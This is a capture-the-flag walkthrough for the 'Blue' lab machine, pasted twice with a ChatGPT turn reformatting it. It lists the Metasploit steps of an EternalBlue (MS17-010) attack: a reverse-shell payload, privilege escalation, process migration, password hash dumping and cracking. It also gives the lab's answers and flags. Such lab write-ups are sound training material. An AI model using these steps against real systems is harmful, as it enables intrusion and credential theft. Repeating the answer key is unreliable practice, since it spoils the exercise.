# Blue Writeup

## Task 1 - Recon

Scan the machine. (If you are unsure how to tackle this, I recommend checking out the Nmap room)

- No answer needed

**How many ports are open with a port number under 1000?**  
`3`

**What is this machine vulnerable to? (Answer in the form of: ms??-???, ex: ms08-067)**  
`ms17-010`

---

## Task 2 - Gain Access

Start Metasploit  
- No answer needed

**Find the exploitation code we will run against the machine. What is the full path of the code?**  
`exploit/windows/smb/ms17_010_eternalblue`

**Show options and set the one required value. What is the name of this value? (ALL CAPS)**  
`RHOSTS`

Enter the following command before exploit:

set payload windows/x64/shell/reverse_tcp

yaml
Copy code

Run exploit.  
- No answer needed

Background the shell (CTRL + Z).  
- No answer needed

---

## Task 3 - Escalate

Background previous shell if not done.  
Research how to convert shell to meterpreter.

**What is the name of the module used?**  
`post/multi/manage/shell_to_meterpreter`

**Show options. What option must be changed?**  
`SESSION`

Set value, run module.  
- No answer needed

Select the meterpreter session.  
- No answer needed

Verify SYSTEM privilege:

getsystem
whoami

yaml
Copy code

Background shell and reselect meterpreter session.  
- No answer needed

List processes:

ps

css
Copy code

Find a SYSTEM process near the bottom, note PID.  
- No answer needed

Migrate:

migrate PROCESS_ID

yaml
Copy code

- No answer needed

---

## Task 4 - Cracking

Dump hashes:

hashdump

markdown
Copy code

**What is the name of the non-default user?**  
`Jon`

Copy Jon's password hash into a file and crack it.

**What is the cracked password?**  
`alqfna22`

---

## Task 5 - Find Flags

Locate the three flags on the system.

**Flag 1 (system root):**  
`flag{access_the_machine}`

**Flag 2 (where Windows stores passwords):**  
`flag{sam_database_elevated_access}`

**Flag 3 (valuable admin location):**  
`flag{admin_documents_can_be_valuable}`






You said:
một trang code để copy 1 lần thôi


ChatGPT said:
markdown
Copy code
# Blue Writeup

## Task 1 - Recon

Scan the machine.

How many ports are open with a port number under 1000?  
`3`

What is this machine vulnerable to?  
`ms17-010`

---

## Task 2 - Gain Access

Find the exploit:  
`exploit/windows/smb/ms17_010_eternalblue`

Required value:  
`RHOSTS`

Set payload:

set payload windows/x64/shell/reverse_tcp

yaml
Copy code

Run exploit and background shell.

---

## Task 3 - Escalate

Module used:  
`post/multi/manage/shell_to_meterpreter`

Required option:  
`SESSION`

Run the module.

Verify admin:

getsystem
whoami

yaml
Copy code

List processes:

ps

arduino
Copy code

Migrate to SYSTEM process:

migrate PROCESS_ID

yaml
Copy code

---

## Task 4 - Cracking

User found from hashdump:  
`Jon`

Cracked password:  
`alqfna22`

---

## Task 5 - Flags

Flag 1:  
`flag{access_the_machine}`

Flag 2:  
`flag{sam_database_elevated_access}`

Flag 3:  
`flag{admin_documents_can_be_valuable}`






